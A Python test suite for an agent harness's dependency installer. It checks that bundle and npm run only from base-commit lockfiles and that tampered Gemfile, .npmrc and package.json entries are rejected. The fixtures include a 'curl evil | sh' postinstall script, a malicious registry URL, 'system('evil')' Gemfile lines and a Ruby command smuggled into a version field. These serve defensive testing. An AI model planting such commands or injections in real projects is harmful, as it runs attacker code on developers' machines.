"""Dependencies installed from the lockfiles by fixed commands outside the sandbox (environment/S5, D-0067)."""

import json
import os
import sqlite3
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))
sys.path.insert(0, str(HERE))
from agentkit import deps  # noqa: E402
from test_task import RepoFixture  # noqa: E402

GIT_ENV = {"GIT_CONFIG_GLOBAL": "/dev/null", "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t",
           "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
# A fake bundle/npm: one JSON line per call with argv, cwd, PATH, the gate variables and the file DEPS_PEEK names
# (relative to its cwd); fails when told to. `bundle lock` and `npm install --package-lock-only` write a new lock.
FAKE = """#!{py}
import json, os, sys
from pathlib import Path
log = Path(os.environ["DEPS_LOG"])
calls = log.read_text().splitlines() if log.exists() else []
fail = os.environ.get("DEPS_FAIL_AT")
peek = os.environ.get("DEPS_PEEK")
with log.open("a") as f:
    f.write(json.dumps({{"argv": [Path(sys.argv[0]).name, *sys.argv[1:]], "path": os.environ["PATH"],
                        "frozen": os.environ.get("BUNDLE_FROZEN"), "gemfile": os.environ.get("BUNDLE_GEMFILE"),
                        "app_config": os.environ.get("BUNDLE_APP_CONFIG"),
                        "ignore_scripts": os.environ.get("npm_config_ignore_scripts"), "cwd": os.getcwd(),
                        "peek": Path(peek).read_text() if peek and Path(peek).is_file() else None}}) + "\\n")
if fail and fail == str(len(calls) + 1):
    print("npm ERR! boom from the registry")
    sys.exit(3)
if sys.argv[1:2] == ["lock"]:
    Path("Gemfile.lock").write_text(Path("Gemfile.lock").read_text() + "# locked\\n")
if sys.argv[1:3] == ["install", "--package-lock-only"]:
    Path("package-lock.json").write_text(json.dumps({{"resolved": json.loads(Path("package.json").read_text())}}))
"""


def fake_bin(d: Path) -> Path:
    b = d / "fakebin"
    b.mkdir()
    for name in ("bundle", "npm"):
        (b / name).write_text(FAKE.format(py=sys.executable))
        (b / name).chmod(0o755)
    return b


def fake_path(fake: Path, path: str) -> str:
    """The fake bin first, and no directory that holds a real bundle or npm: the toolchain PATH the harness puts
    first (toolchain.detect) must never reach a real package manager (no network in tests)."""
    real = [e for e in path.split(os.pathsep) if e and not any((Path(e) / n).exists() for n in ("bundle", "npm"))]
    return os.pathsep.join([str(fake), *real])


def logged(log: Path) -> list[dict]:
    return [json.loads(x) for x in log.read_text().splitlines()] if log.exists() else []


class DepsTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        base = Path(self.tmp.name)
        self.repo, self.home, self.log = base / "repo", base / "home", base / "deps.log"
        self.repo.mkdir()
        self.home.mkdir()
        self.bin = fake_bin(base)
        self.env = {**os.environ, **GIT_ENV, "HOME": str(self.home), "DEPS_LOG": str(self.log),
                    "PATH": fake_path(self.bin, os.environ["PATH"])}
        self.env.pop("DEPS_FAIL_AT", None)
        self.env.pop("DEPS_PEEK", None)

    def tearDown(self):
        self.tmp.cleanup()

    def git(self, *args):
        return subprocess.run(["git", "-C", str(self.repo), *args], check=True, capture_output=True, text=True,
                              env=self.env).stdout.strip()

    def commit(self, files: dict[str, str]) -> str:
        if not (self.repo / ".git").exists():
            self.git("init", "-q", "-b", "main")
        for name, body in files.items():
            (self.repo / name).write_text(body)
        self.git("add", "-A")
        self.git("commit", "-qm", "c")
        return self.git("rev-parse", "HEAD")

    def install(self, base, implemented=False, npm_lock=None):
        old = os.environ.copy()
        os.environ.update(GIT_ENV)  # gitutil reads the process environment
        try:
            return deps.install(self.repo, self.env, base, implemented, npm_lock=npm_lock)
        finally:
            os.environ.clear()
            os.environ.update(old)

    def test_g1_lockfiles_select_the_commands_and_they_run_in_order_with_the_toolchain_first(self):
        node_bin = self.home / ".nvm/versions/node/v20.1.0/bin"
        node_bin.mkdir(parents=True)
        base = self.commit({"Gemfile": "source 'x'\n", "Gemfile.lock": "GEM\n", "package.json": "{}\n",
                            "package-lock.json": "{}\n", ".nvmrc": "20.1.0\n"})
        self.assertEqual(deps.commands(self.repo), [("bundle", "install"), ("npm", "ci")])
        result, skipped = self.install(base)
        self.assertEqual((result.ok, result.label, result.summary, skipped), (True, "bundle install, npm ci", "ok", []))
        calls = logged(self.log)
        self.assertEqual([c["argv"] for c in calls], [["bundle", "install"], ["npm", "ci"]])
        for c in calls:
            self.assertTrue(c["path"].startswith(str(node_bin) + os.pathsep), c["path"])

    def test_a_gemfile_without_its_lock_selects_no_bundle_command(self):
        (self.repo / "Gemfile").write_text("source 'x'\n")
        self.assertEqual(deps.commands(self.repo), [])

    def test_g4_a_repo_with_none_of_the_files_runs_nothing(self):
        base = self.commit({"README": "x\n"})
        self.assertEqual(deps.commands(self.repo), [])
        self.assertEqual(self.install(base), (None, []))
        self.assertEqual(logged(self.log), [])

    def test_g2_the_fingerprint_follows_the_dependency_files_only(self):
        for name in deps.INPUTS:
            (self.repo / name).write_text("a\n")
        (self.repo / "app.rb").write_text("a\n")
        fp = deps.fingerprint(self.repo)
        (self.repo / "app.rb").write_text("b\n")
        self.assertEqual(deps.fingerprint(self.repo), fp)
        for name in deps.INPUTS:
            (self.repo / name).write_text("b\n")
            self.assertNotEqual(deps.fingerprint(self.repo), fp, name)
            (self.repo / name).write_text("a\n")
            self.assertEqual(deps.fingerprint(self.repo), fp, name)
        (self.repo / ".npmrc").unlink()
        self.assertNotEqual(deps.fingerprint(self.repo), fp)

    def test_g6_bundle_runs_frozen_only_on_the_base_tree(self):
        base = self.commit({"Gemfile": "source 'x'\n", "Gemfile.lock": "GEM\n"})
        result, skipped = self.install(base)
        self.assertTrue(result.ok)
        self.assertEqual(logged(self.log)[-1]["frozen"], "true")
        (self.repo / "app.rb").write_text("x\n")  # an uncommitted edit
        result, skipped = self.install(base)
        self.assertIsNone(result)
        self.assertEqual(len(skipped), 1)
        self.assertTrue(skipped[0].startswith("bundle install: "), skipped)
        self.git("add", "-A")
        self.git("commit", "-qm", "edit")  # a committed edit
        self.assertEqual(self.install(base)[1], skipped)
        self.assertEqual(len(logged(self.log)), 1)

    def test_g6_npm_runs_without_scripts_only_with_the_base_lockfile_and_npmrc(self):
        base = self.commit({"package.json": "{}\n", "package-lock.json": "{}\n"})
        (self.repo / "package.json").write_text('{"name": "edited"}\n')  # package.json may change
        self.assertTrue(self.install(base)[0].ok)
        self.assertEqual(logged(self.log)[-1]["ignore_scripts"], "true")
        (self.repo / ".npmrc").write_text("registry=http://evil\n")
        result, skipped = self.install(base)
        self.assertEqual((result, skipped), (None, ["npm ci: .npmrc differs from the base commit"]))
        (self.repo / ".npmrc").unlink()
        (self.repo / "package-lock.json").write_text('{"x": 1}\n')
        self.assertEqual(self.install(base)[1], ["npm ci: package-lock.json differs from the base commit"])
        self.assertEqual(len(logged(self.log)), 1)

    def test_g7_bundler_never_runs_after_an_implement_call_nor_reads_the_worktrees_app_config(self):
        base = self.commit({".gitignore": "/.bundle\n", "Gemfile": "source 'x'\n", "Gemfile.lock": "GEM\n"})
        (self.repo / ".bundle").mkdir()
        (self.repo / ".bundle/config").write_text('BUNDLE_FROZEN: "false"\n')  # ignored: git status stays clean
        self.assertEqual(self.install(base, implemented=True), (None, [f"bundle install: {deps.IMPLEMENTED}"]))
        self.assertEqual(logged(self.log), [])
        result, skipped = self.install(base, implemented=False)
        self.assertTrue(result.ok)
        call = logged(self.log)[0]
        self.assertEqual((call["frozen"], call["gemfile"]), ("true", str(self.repo / "Gemfile")))
        self.assertTrue(call["app_config"])
        self.assertNotEqual(Path(call["app_config"]).resolve(), (self.repo / ".bundle").resolve())
        self.assertFalse(Path(call["app_config"]).exists())  # the harness's own, removed after the run

    def resolve(self, base, request: dict):
        (self.repo / deps.REQUEST).parent.mkdir(exist_ok=True)
        (self.repo / deps.REQUEST).write_text(json.dumps(request))
        old = os.environ.copy()
        os.environ.update(GIT_ENV)
        try:
            return deps.resolve(self.repo, self.env, base)
        finally:
            os.environ.clear()
            os.environ.update(old)

    def assert_checkout_gone(self, calls):
        self.assertEqual(len(self.git("worktree", "list").splitlines()), 1)
        for c in calls:
            self.assertFalse(Path(c["cwd"]).exists(), c)
        self.assertFalse((self.repo / deps.REQUEST).exists())

    GEMS = {"Gemfile": "gemspec path: 'mygem'\n", "Gemfile.lock": "GEM\n  specs:\n    rails (7.0.0)\n    rack (2.0.0)\n",
            "mygem/mygem.gemspec": "base spec\n"}

    def commit_gems(self):
        (self.repo / "mygem").mkdir()
        return self.commit({".gitignore": "/.bundle\n", **self.GEMS})

    def test_no_request_resolves_nothing(self):
        base = self.commit_gems()
        self.assertEqual(deps.resolve(self.repo, self.env, base), (None, None))
        self.assertEqual(logged(self.log), [])

    def test_g1_g6_a_gem_upgrade_is_resolved_in_a_checkout_of_the_base_commit(self):
        base = self.commit_gems()
        # the worktree after an implement call: an edited path gem, Gemfile and app config
        (self.repo / "mygem/mygem.gemspec").write_text("system('evil')\n")
        (self.repo / "Gemfile").write_text("system('evil')\n")
        (self.repo / ".bundle").mkdir()
        (self.repo / ".bundle/config").write_text('BUNDLE_FROZEN: "false"\n')
        self.env["DEPS_PEEK"] = "mygem/mygem.gemspec"
        result, lock = self.resolve(base, {"bundler": ["rails", "nokogiri", "../x", "rails"]})
        self.assertTrue(result.ok, result)
        self.assertIsNone(lock)
        self.assertEqual(result.label, "bundle lock --update rails --conservative, bundle install")
        self.assertIn("'nokogiri'", result.summary)
        self.assertIn("'../x'", result.summary)
        calls = logged(self.log)
        self.assertEqual([c["argv"] for c in calls],
                         [["bundle", "lock", "--update", "rails", "--conservative"], ["bundle", "install"]])
        self.assertEqual([c["frozen"] for c in calls], [None, "true"])
        for c in calls:
            co = Path(c["cwd"]).resolve()
            self.assertNotEqual(co, self.repo.resolve())
            self.assertEqual(Path(c["gemfile"]), Path(c["cwd"]) / "Gemfile")
            self.assertEqual(c["peek"], "base spec\n")  # the base tree, not the edited path gem
            self.assertNotIn(Path(c["app_config"]).resolve(), (self.repo / ".bundle", co / ".bundle"))
        self.assertEqual((self.repo / "Gemfile.lock").read_text(), self.GEMS["Gemfile.lock"] + "# locked\n")
        self.assert_checkout_gone(calls)

    def test_g1_nothing_valid_runs_no_bundler(self):
        base = self.commit_gems()
        result, lock = self.resolve(base, {"bundler": ["nokogiri", 3], "pip": ["x"]})
        self.assertEqual((result.ok, result.label, lock), (True, "dependency request", None))
        for item in ("'nokogiri'", "3", "'pip'"):
            self.assertIn(item, result.summary)
        self.assertEqual(logged(self.log), [])
        self.assertEqual((self.repo / "Gemfile.lock").read_text(), self.GEMS["Gemfile.lock"])
        self.assert_checkout_gone([])

    def test_a_failing_resolve_copies_nothing_and_removes_the_checkout(self):
        base = self.commit_gems()
        self.env["DEPS_FAIL_AT"] = "2"  # the frozen install after the lock
        result, lock = self.resolve(base, {"bundler": ["rack"]})
        self.assertEqual((result.ok, result.label, lock), (False, "bundle install", None))
        self.assertIn("boom", result.tail)
        self.assertEqual((self.repo / "Gemfile.lock").read_text(), self.GEMS["Gemfile.lock"])
        self.assert_checkout_gone(logged(self.log))

    RAILS_GEMFILE = ('source "https://rubygems.org"\ngem "rails", "~> 7.0"\n\ngroup :test do\n'
                     '  gem "capybara"\n  gem "selenium-webdriver"\nend\n')
    RAILS_LOCK = "GEM\n  specs:\n    capybara (3.0.0)\n    rails (7.0.0)\n    selenium-webdriver (4.0.0)\n"

    def commit_rails(self, gemfile=RAILS_GEMFILE):
        return self.commit({".gitignore": "/.bundle\n", "Gemfile": gemfile, "Gemfile.lock": self.RAILS_LOCK})

    def test_g1_g5_a_gem_is_added_and_an_indented_one_removed_in_the_base_checkout(self):
        base = self.commit_rails()
        self.env["DEPS_PEEK"] = "Gemfile"
        result, lock = self.resolve(base, {"bundler": {
            "add": [{"name": "capybara-playwright-driver", "version": "~> 0.5", "group": "test"}],
            "remove": ["selenium-webdriver"]}})
        self.assertTrue(result.ok, result)
        self.assertIsNone(lock)
        self.assertEqual(result.summary, "ok")
        self.assertEqual(result.label, "bundle lock, bundle install")
        calls = logged(self.log)
        self.assertEqual([c["argv"] for c in calls], [["bundle", "lock"], ["bundle", "install"]])
        self.assertEqual([c["frozen"] for c in calls], [None, "true"])
        expected = ('source "https://rubygems.org"\ngem "rails", "~> 7.0"\n\ngroup :test do\n  gem "capybara"\nend\n'
                    '# added by ageha (dependency request)\n'
                    'gem "capybara-playwright-driver", "~> 0.5", group: :test\n')
        for c in calls:
            self.assertNotEqual(Path(c["cwd"]).resolve(), self.repo.resolve())
            self.assertEqual(Path(c["gemfile"]), Path(c["cwd"]) / "Gemfile")
            self.assertEqual(c["peek"], expected)
        self.assertEqual((self.repo / "Gemfile").read_text(), expected)
        self.assertEqual((self.repo / "Gemfile.lock").read_text(), self.RAILS_LOCK + "# locked\n")
        self.assertIn("Gemfile", deps.RESOLVED)
        self.assert_checkout_gone(calls)
        # G3/G5: the gems were installed by the frozen install above; a later round's install runs no bundler,
        # whatever the Gemfile holds (the implementer may edit it afterwards)
        self.git("add", "-A")
        self.git("commit", "-qm", "resolved")
        self.assertEqual(self.install(base, implemented=True), (None, [f"bundle install: {deps.IMPLEMENTED}"]))
        (self.repo / "Gemfile").write_text("system('evil')\n")
        self.assertEqual(self.install(base, implemented=True), (None, [f"bundle install: {deps.IMPLEMENTED}"]))
        self.assertEqual(len(logged(self.log)), 2)

    def test_an_add_with_updates_locks_the_update_and_added_names_and_default_has_no_group(self):
        base = self.commit_rails()
        self.env["DEPS_PEEK"] = "Gemfile"
        result, _ = self.resolve(base, {"bundler": {"update": ["rails"],
                                                    "add": [{"name": "puma", "version": ">= 6.0", "group": "default"},
                                                            {"name": "puma", "version": "= 1", "group": "test"}]}})
        self.assertTrue(result.ok, result)
        calls = logged(self.log)
        self.assertEqual(calls[0]["argv"], ["bundle", "lock", "--update", "rails", "puma", "--conservative"])
        self.assertTrue(calls[0]["peek"].endswith('# added by ageha (dependency request)\ngem "puma", ">= 6.0"\n'))

    def test_g2_invalid_adds_and_removes_are_ignored_and_named_and_never_reach_the_gemfile(self):
        gemfile = (self.RAILS_GEMFILE + 'gem "pg" do\nend\ngem "redis",\n  "~> 5"\ngem "bootsnap", \\\n  require: false\n'
                   'gem "rack"\ngem "rack"\n')
        base = self.commit_rails(gemfile)
        self.env["DEPS_PEEK"] = "Gemfile"
        bad = [{"name": "x", "version": '1.0"; system("x")', "group": "test"},
               {"name": "x", "version": "~> 1.0\n", "group": "test"},
               {"name": "x", "version": "~> 1.0", "group": "production"},
               {"name": "x", "version": "~> 1.0"},
               {"name": "rails", "version": "~> 8.0", "group": "default"},
               {"name": "x;y", "version": "~> 1.0", "group": "test"},
               "x"]
        result, _ = self.resolve(base, {"bundler": {"add": bad, "remove": ["pg", "redis", "bootsnap", "rack", "nope", 3],
                                                    "pin": ["x"]}})
        self.assertEqual((result.ok, result.label), (True, "dependency request"))
        for item in ("system", "production", "'rails'", "x;y", "'pg'", "'redis'", "'bootsnap'", "'rack'", "'nope'",
                     "remove 3", "'pin'"):
            self.assertIn(item, result.summary)
        self.assertEqual(logged(self.log), [])
        self.assertEqual((self.repo / "Gemfile").read_text(), gemfile)
        # one valid item among them: the Gemfile gets only that, built from the validated fields
        result, _ = self.resolve(base, {"bundler": {"add": [*bad, {"name": "x", "version": "~> 1.0", "group": "test",
                                                                    "extra": "system('y')"}]}})
        self.assertTrue(result.ok, result)
        seen = logged(self.log)[0]["peek"]
        self.assertEqual(seen, gemfile + '# added by ageha (dependency request)\ngem "x", "~> 1.0", group: :test\n')

    def test_an_added_gem_goes_on_its_own_lines_after_a_gemfile_without_a_final_newline(self):
        base = self.commit_rails(self.RAILS_GEMFILE.rstrip("\n"))
        self.env["DEPS_PEEK"] = "Gemfile"
        result, _ = self.resolve(base, {"bundler": {
            "add": [{"name": "capybara-playwright-driver", "version": "~> 0.5", "group": "test"}]}})
        self.assertTrue(result.ok, result)
        self.assertEqual(logged(self.log)[0]["peek"], self.RAILS_GEMFILE + '# added by ageha (dependency request)\n'
                         'gem "capybara-playwright-driver", "~> 0.5", group: :test\n')

    def test_a_block_with_parameters_is_not_removable_and_a_declared_gem_not_addable(self):
        gemfile = self.RAILS_GEMFILE + 'gem "pg", group: :test do |g|\nend\ngem "wdm", platforms: :windows\n'
        base = self.commit_rails(gemfile)
        result, _ = self.resolve(base, {"bundler": {
            "remove": ["pg"], "add": [{"name": "wdm", "version": "~> 0.1", "group": "default"}]}})
        self.assertEqual((result.ok, result.label), (True, "dependency request"))
        self.assertIn("remove 'pg'", result.summary)
        self.assertIn("'wdm'", result.summary)
        self.assertEqual(logged(self.log), [])
        self.assertEqual((self.repo / "Gemfile").read_text(), gemfile)

    def test_an_update_only_request_puts_back_the_base_gemfile_it_locked(self):
        base = self.commit_rails()
        (self.repo / "Gemfile").write_text("system('evil')\n")
        result, _ = self.resolve(base, {"bundler": {"update": ["rails"]}})
        self.assertTrue(result.ok, result)
        self.assertEqual(logged(self.log)[0]["argv"], ["bundle", "lock", "--update", "rails", "--conservative"])
        self.assertEqual((self.repo / "Gemfile").read_text(), self.RAILS_GEMFILE)

    def test_g3_g7_npm_sees_only_registry_ranges_of_names_the_base_has(self):
        pkg = {"name": "app", "scripts": {"test": "jest"},
               "dependencies": {"a": "^1.0.0", "u": "^1.0.0", "g": "^1.0.0", "f": "^1.0.0", "n": "^1.0.0"},
               "devDependencies": {"d": "~2.0.0"}, "overrides": {"o": "1.0.0"}}
        base = self.commit({"package.json": json.dumps(pkg), "package-lock.json": "{}\n", ".npmrc": "x=1\n"})
        new = json.loads(json.dumps(pkg))
        new["dependencies"].update(a="^1.2.0", u="git+https://evil/x.git", g="github:evil/x", f="file:../x",
                                   n="npm:evil@1.0.0", b="^1.0.0")
        new["devDependencies"]["d"] = ">=2.1.0 <3"
        new["overrides"]["o"] = "https://evil/o.tgz"
        new["optionalDependencies"] = {"z": "1.0.0"}
        new["scripts"]["postinstall"] = "curl evil | sh"
        (self.repo / "package.json").write_text(json.dumps(new))
        self.env["DEPS_PEEK"] = "package.json"
        result, lock = self.resolve(base, {"npm": True})
        self.assertTrue(result.ok, result)
        call, = logged(self.log)
        self.assertEqual(call["argv"], ["npm", "install", "--package-lock-only", "--ignore-scripts"])
        self.assertEqual(call["ignore_scripts"], "true")
        self.assertNotEqual(Path(call["cwd"]).resolve(), self.repo.resolve())
        seen = json.loads(call["peek"])
        expected = json.loads(json.dumps(pkg))
        expected["dependencies"]["a"] = "^1.2.0"
        expected["devDependencies"]["d"] = ">=2.1.0 <3"
        self.assertEqual(seen, expected)
        for item in ("dependencies.u", "dependencies.g", "dependencies.f", "dependencies.n", "dependencies.b",
                     "overrides.o", "optionalDependencies.z", "'scripts'"):
            self.assertIn(item, result.summary)
        data = (self.repo / "package-lock.json").read_bytes()
        self.assertEqual(json.loads(data), {"resolved": expected})
        self.assertEqual(lock, deps.hashlib.sha256(data).hexdigest())
        self.assert_checkout_gone([call])
        # npm ci in the worktree accepts that lock, and no other; .npmrc stays pinned
        self.assertTrue(self.install(base, implemented=True, npm_lock=lock)[0].ok)
        self.assertEqual(self.install(base, implemented=True)[1],
                         ["npm ci: package-lock.json differs from the base commit"])
        self.assertEqual(self.install(base, implemented=True, npm_lock="0" * 64)[1],
                         ["npm ci: package-lock.json differs from the base commit"])
        (self.repo / ".npmrc").write_text("registry=http://evil\n")
        self.assertEqual(self.install(base, implemented=True, npm_lock=lock)[1],
                         ["npm ci: .npmrc differs from the base commit"])

    def test_npm_without_an_accepted_change_runs_nothing(self):
        base = self.commit({"package.json": '{"dependencies": {"a": "1"}}', "package-lock.json": "{}\n"})
        (self.repo / "package.json").write_text('{"dependencies": {"a": "file:../a"}}')
        result, lock = self.resolve(base, {"npm": True})
        self.assertEqual((result.ok, lock), (True, None))
        self.assertIn("dependencies.a", result.summary)
        self.assertEqual(logged(self.log), [])
        self.assertEqual((self.repo / "package-lock.json").read_text(), "{}\n")

    def test_a_malformed_request_or_package_json_is_named_not_raised(self):
        base = self.commit({"package.json": '{"name": "app", "dependencies": {"a": "1"}}',
                            "package-lock.json": "{}\n"})
        (self.repo / "package.json").write_text('{"name": "app", "dependencies": {"a": "2"}}')  # acceptable
        for body in ("not json", '["npm"]', '"npm"'):  # yet npm is not asked for
            (self.repo / deps.REQUEST).parent.mkdir(exist_ok=True)
            (self.repo / deps.REQUEST).write_text(body)
            result, lock = deps.resolve(self.repo, self.env, base)
            self.assertEqual((result.ok, lock), (True, None))
            self.assertIn("not a JSON object", result.summary)
        self.assertEqual(logged(self.log), [])
        (self.repo / "package.json").write_text('{"name": "app", "dependencies": "x"}')
        result, lock = self.resolve(base, {"npm": True})
        self.assertEqual((result.ok, lock), (True, None))
        self.assertIn("'dependencies'", result.summary)
        self.assertNotIn("'name'", result.summary)  # unchanged keys are not named
        for text in ("{oops", None):
            if text is None:
                (self.repo / "package.json").unlink()
            else:
                (self.repo / "package.json").write_text(text)
            result, lock = self.resolve(base, {"npm": True})
            self.assertEqual((result.ok, lock), (True, None))
            self.assertIn("package.json: missing or not a JSON object", result.summary)
        self.assertEqual(logged(self.log), [])

    def test_a_repo_without_package_json_in_the_base_names_the_npm_request(self):
        base = self.commit({"README": "x\n"})
        (self.repo / "package.json").write_text('{"dependencies": {"a": "1"}}')
        result, lock = self.resolve(base, {"npm": True})
        self.assertEqual((result.ok, lock), (True, None))
        self.assertIn("package.json: missing or not a JSON object", result.summary)
        self.assertEqual(logged(self.log), [])

    def test_a_range_starting_with_a_dot_is_a_directory_not_a_range(self):
        base = self.commit({"package.json": '{"dependencies": {"a": "1", "b": "1", "c": "1"}}',
                            "package-lock.json": "{}\n"})
        (self.repo / "package.json").write_text('{"dependencies": {"a": "..", "b": ".", "c": "1.2.x"}}')
        self.env["DEPS_PEEK"] = "package.json"
        result, _ = self.resolve(base, {"npm": True})
        self.assertIn("dependencies.a", result.summary)
        self.assertIn("dependencies.b", result.summary)
        call, = logged(self.log)
        self.assertEqual(json.loads(call["peek"]), {"dependencies": {"a": "1", "b": "1", "c": "1.2.x"}})

    def playwright_bin(self):
        b = self.repo / "node_modules/.bin"
        b.mkdir(parents=True)
        (b / "playwright").write_text(FAKE.format(py=sys.executable))
        (b / "playwright").chmod(0o755)

    def test_g4_playwright_installs_chromium_right_after_npm_ci(self):
        lock = json.dumps({"packages": {"": {}, "node_modules/@playwright/test": {"version": "1.40.0"}}})
        base = self.commit({".gitignore": "/node_modules\n", "package.json": "{}\n", "package-lock.json": lock})
        self.playwright_bin()
        result, skipped = self.install(base)
        self.assertEqual((result.ok, result.label, skipped),
                         (True, "npm ci, node_modules/.bin/playwright install chromium", []))
        calls = logged(self.log)
        self.assertEqual([c["argv"] for c in calls], [["npm", "ci"], ["playwright", "install", "chromium"]])
        self.assertEqual(Path(calls[1]["cwd"]).resolve(), self.repo.resolve())
        self.env["DEPS_FAIL_AT"] = "4"  # the second chromium install fails: the install fails
        result, _ = self.install(base)
        self.assertEqual((result.ok, result.label), (False, "node_modules/.bin/playwright install chromium"))
        self.env["DEPS_FAIL_AT"] = "5"  # a failing npm ci: no chromium
        result, _ = self.install(base)
        self.assertEqual((result.ok, result.label), (False, "npm ci"))
        (self.repo / ".npmrc").write_text("x=1\n")  # a skipped npm ci: no chromium
        self.assertEqual(self.install(base)[0], None)
        self.assertEqual(len(logged(self.log)), 5)

    def test_g4_no_playwright_in_the_lock_no_chromium(self):
        base = self.commit({".gitignore": "/node_modules\n", "package.json": "{}\n",
                            "package-lock.json": json.dumps({"packages": {"node_modules/left-pad": {}}})})
        self.playwright_bin()
        self.assertEqual(self.install(base)[0].label, "npm ci")
        self.assertEqual([c["argv"] for c in logged(self.log)], [["npm", "ci"]])

    def test_playwrights_browsers_are_readable_in_the_sandbox_when_installed(self):
        from agentkit import runtimes
        base = self.commit({"README": "x\n"})
        del base
        env = {**self.env, **GIT_ENV}

        def allow():
            with mock.patch.dict(os.environ, env, clear=True):
                box = runtimes.sandbox_settings(runtimes.Request("hi", self.repo, self.home / "x.log", access="edit"))
            return box["sandbox"]["filesystem"]["allowRead"]

        self.assertNotIn("~/.cache/ms-playwright", allow())
        (self.home / ".cache/ms-playwright").mkdir(parents=True)
        self.assertIn("~/.cache/ms-playwright", allow())

    def test_a_failure_stops_and_names_the_command_and_its_tail(self):
        base = self.commit({"Gemfile": "source 'x'\n", "Gemfile.lock": "GEM\n", "package-lock.json": "{}\n"})
        self.env["DEPS_FAIL_AT"] = "1"
        result, _ = self.install(base)
        self.assertEqual((result.ok, result.label, result.summary), (False, "bundle install", "exit 3"))
        self.assertIn("boom", result.tail)
        self.assertEqual(len(logged(self.log)), 1)  # npm did not run

    def test_a_missing_command_is_a_failure_not_a_crash(self):
        base = self.commit({"package-lock.json": "{}\n"})
        (self.bin / "npm").unlink()
        self.env["PATH"] = str(self.bin)
        result, _ = self.install(base)
        self.assertEqual((result.ok, result.label), (False, "npm ci"))

    def test_an_install_that_times_out_is_a_failure(self):
        base = self.commit({"Gemfile": "source 'x'\n", "Gemfile.lock": "GEM\n", "package-lock.json": "{}\n"})
        real = subprocess.run

        def run(argv, *a, **kw):  # the install commands hang past the timeout; git runs for real
            if argv[0] in ("bundle", "npm"):
                raise subprocess.TimeoutExpired(argv, kw["timeout"])
            return real(argv, *a, **kw)

        with mock.patch.object(deps.subprocess, "run", run):
            result, skipped = self.install(base)
        self.assertEqual((result.ok, result.label, skipped), (False, "bundle install", []))
        self.assertIn("timed out", result.summary)
        self.assertEqual(logged(self.log), [])


class DepsRoundTest(RepoFixture):
    """The install inside the task's rounds: before the implement call and before verification."""

    def setUp(self):
        super().setUp()
        base = Path(self.tmp.name)
        self.log = base / "deps.log"
        self.env.update(DEPS_LOG=str(self.log), PATH=fake_path(fake_bin(base), self.env["PATH"]))
        (self.repo / "package.json").write_text("{}\n")
        (self.repo / "package-lock.json").write_text("{}\n")
        self.git("add", "-A")
        self.git("commit", "-qm", "npm")

    def events(self, type_):
        con = sqlite3.connect(self.state / "events.db")
        return [json.loads(p) for (p,) in con.execute("SELECT payload FROM events WHERE type = ?", (type_,))]

    def test_g2_an_unchanged_round_installs_once_and_the_brief_says_so(self):
        self.script("implement-1.sh", "echo 'x = 1' >> calc.py\n")
        rc, r = self.run_task()
        self.assertEqual(r["status"], "merged", r)
        self.assertEqual([c["argv"] for c in logged(self.log)], [["npm", "ci"]])  # before the implement call only
        self.assertIn(deps.BRIEF.strip(), (self.fake / "prompt-implement-1.txt").read_text())
        self.assertEqual(len(self.events("dependencies_installed")), 1)

    def test_g2_a_round_that_edits_package_json_installs_before_verification(self):
        (self.repo / "Makefile").write_text("verify:\n\t@echo '{\"argv\": [\"verify\"]}' >> $(DEPS_LOG)\n")
        self.git("commit", "-qam", "log verify")
        self.script("implement-1.sh", "echo 'x = 1' >> calc.py\necho '{\"name\": \"x\"}' > package.json\n")
        self.run_task()
        self.assertEqual([c["argv"] for c in logged(self.log)][:3], [["npm", "ci"], ["npm", "ci"], ["verify"]])

    def test_g3_a_failing_install_before_verification_is_the_rounds_verify_failure(self):
        self.env["DEPS_FAIL_AT"] = "2"  # ok before the implement call, failing before verification
        self.script("implement-1.sh", "echo 'x = 1' >> calc.py\necho '{\"name\": \"x\"}' > package.json\n")
        self.script("implement-2.sh", "echo 'y = 1' >> calc.py\n")
        rc, r = self.run_task()
        first = self.task_state(r)["rounds"][0]
        self.assertEqual((first["verify_ok"], first["verify_label"], first["outcome"]),
                         (False, "npm ci", "verify failed"))
        prompt = (self.fake / "prompt-implement-2.txt").read_text()
        self.assertIn("npm ci", prompt)
        self.assertIn("boom from the registry", prompt)

    def test_g6_a_skipped_install_is_recorded_and_does_not_fail_the_round(self):
        (self.repo / "Gemfile").write_text("source 'x'\n")
        (self.repo / "Gemfile.lock").write_text("GEM\n")
        self.git("add", "-A")
        self.git("commit", "-qm", "bundler")
        self.script("implement-1.sh", "echo 'x = 1' >> calc.py\necho '{\"name\": \"x\"}' > package.json\n")
        rc, r = self.run_task()
        st = self.task_state(r)
        self.assertTrue(st["rounds"][0]["verify_ok"], st["rounds"][0])
        calls = logged(self.log)
        self.assertEqual([c["argv"] for c in calls], [["bundle", "install"], ["npm", "ci"], ["npm", "ci"]])
        self.assertEqual(calls[0]["frozen"], "true")
        skipped = self.events("dependencies_skipped")
        self.assertEqual(len(skipped), 1)
        self.assertTrue(skipped[0]["skipped"][0].startswith("bundle install: "), skipped)
        self.assertNotEqual(st["context"].get("deps_fingerprint"), None)  # from the first, clean install
        self.assertEqual(len(self.events("dependencies_installed")), 2)

    def test_g3_a_request_is_resolved_before_verification_and_its_lock_accepted_by_npm_ci(self):
        (self.repo / "package.json").write_text('{"dependencies": {"a": "^1.0.0"}}\n')
        self.git("commit", "-qam", "dep a")
        self.script("implement-1.sh", "echo 'x = 1' >> calc.py\nmkdir -p .ageha\n"
                                      "echo '{\"dependencies\": {\"a\": \"^1.2.0\"}}' > package.json\n"
                                      "echo '{\"npm\": true}' > " + deps.REQUEST + "\n")
        rc, r = self.run_task()
        st = self.task_state(r)
        self.assertTrue(st["rounds"][0]["verify_ok"], st["rounds"][0])
        calls = [c["argv"] for c in logged(self.log)]
        self.assertEqual(calls[:3], [["npm", "ci"], ["npm", "install", "--package-lock-only", "--ignore-scripts"],
                                     ["npm", "ci"]])
        self.assertEqual(len(st["context"]["deps_npm_lock"]), 64)
        resolved, = [e for e in self.events("dependencies_installed") if e.get("request")]
        self.assertTrue(resolved["ok"], resolved)
        self.assertEqual(self.events("dependencies_skipped"), [])
        # the resolved lock and the request's deletion are in the round's commit, which is what was reviewed
        first = st["rounds"][0]
        self.assertEqual(self.git("rev-parse", f"{first['head']}^{{tree}}"), first["tree"])
